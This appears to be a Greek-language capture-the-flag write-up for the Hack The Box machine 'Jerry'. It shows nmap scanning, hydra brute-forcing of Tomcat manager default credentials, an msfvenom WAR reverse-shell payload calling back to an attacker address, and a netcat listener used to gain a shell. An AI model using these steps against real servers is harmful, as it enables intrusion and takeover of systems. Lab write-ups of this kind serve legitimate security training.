---
title: "Jerry"
description: "Η διαδρομή στο μηχάνημα Jerry του Hack The Box: αναγνώριση υπηρεσιών, Tomcat και τα βήματα της εργαστηριακής άσκησης."
section: lab
date: "2020-10-14T10:00:00+03:00"
permalink: "/posts/Jerry/"
image:
  path: /assets/img/jerry/machine.webp
  alt: "Η σελίδα του Jerry στο Hack The Box"
lab:
  platform: Hack The Box
  kind: machine
  topic: Windows
  tools: [nmap, hydra, msfvenom]
---

# Σε γενικές γραμμές.

![Η σελίδα του Jerry στο Hack The Box](/assets/img/jerry/machine.webp)

### Host discovery
Για το host descovery θα χρησιμοποιησουμε το nmap!

```shell
nmap -sV -sC 10.10.10.95
```

Αυτό το μηχάνημα έχει ανοιχτή την 8080 port και τρέχει 'Apache Tomcat/Coyote JSP engine' το οποίο είναι ένα HTTP web server environment οπου μπορείς να τρέξεις java εφαρμογές.

![Τα αποτελέσματα του nmap για το Jerry](/assets/img/jerry/nmap.webp)

![Η αρχική σελίδα του Apache Tomcat 7](/assets/img/jerry/tomcat.webp)

![Η σελίδα 401 του Tomcat](/assets/img/jerry/unauthorized.webp)

Μπαίνοντας στο http://http://10.10.10.95:8080/manager/ και κανουμε login με τα παραπανω default credetials.

## Bruteforcing tomcat default creds with Hydra and seclists

Ένας δεύτερος τρόπος είναι να κάνουμε bruteforce attack το login page του tomcat.
Οπότε ανοίγουμε το burpsuite αντιγράφουμε το request και έπειτα το χρησιμοποιούμε μέσω του hydra για να βρούμε ονομα και κωδικο του tomcat.
αρχικά κάνουμε εγκατάσταση την wordlist για τους default κωδικους του tomcat

```terminal
sudo apt install seclists
hydra -C /user/share/seclists/Passwords/Default-Credentials/tomcat-betterdefaultpasslist.txt http-get://10.10.10.95:8080/manager/html
```

![Η έξοδος του hydra](/assets/img/jerry/hydra.webp)

Κάνοντας login στο http://10.10.10.95:8080/manager βάζουμε τους τα credetials που βρηκαμε παραπανω.

![Το παράθυρο σύνδεσης του Tomcat Manager](/assets/img/jerry/login.webp)

και βλέπουμε οτι επιτυχως εχουμε εισελθει στο tomcat dashboard. 
Εκεί βλέπουμε οτι μπορούμε να ανεβάσουμε αρχεία. Ανεβάζοντας ενα payload ίσως είναι αρκετό να μας δώσει προσβαση στον server.

![Η φόρμα του Tomcat Manager για αρχεία WAR](/assets/img/jerry/deploy.webp)

## generating payloads

Θα χρησιμοποησουμε το msfvenom ωστε να δημιουργησουμε ενα payload και να το ανεβασουμε και επειτα κανουμε Setup τον Netcat listener.

```terminal
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.9 LPORT=1234 -f war > exploit.war
```
Κάνουμε unzip to αρχειο που δημιουργήσαμε για να δουμε το ονομα του jsp file που εχουμε ωστε να το βάλουμε στο url οταν χρειστει να τρέξουμε το payload.
Επειτα συνδεομαστε στο netcat listener απο το target host.

```terminal
unzip exploit.war
```

![Τα περιεχόμενα του αρχείου WAR](/assets/img/jerry/jsp.webp)

```terminal
nc -nlvp 1234
```

Επειτα πηγαίνουμε στο http://10.10.10.95:8080/exploit/mroilmcirxmx.jsp

και βλέπουμε οτι επιτυχώς έχουμε πρόσβαση στο host

![Το τερματικό με τα αρχεία των flags, με τις τιμές καλυμμένες](/assets/img/jerry/flags.webp)

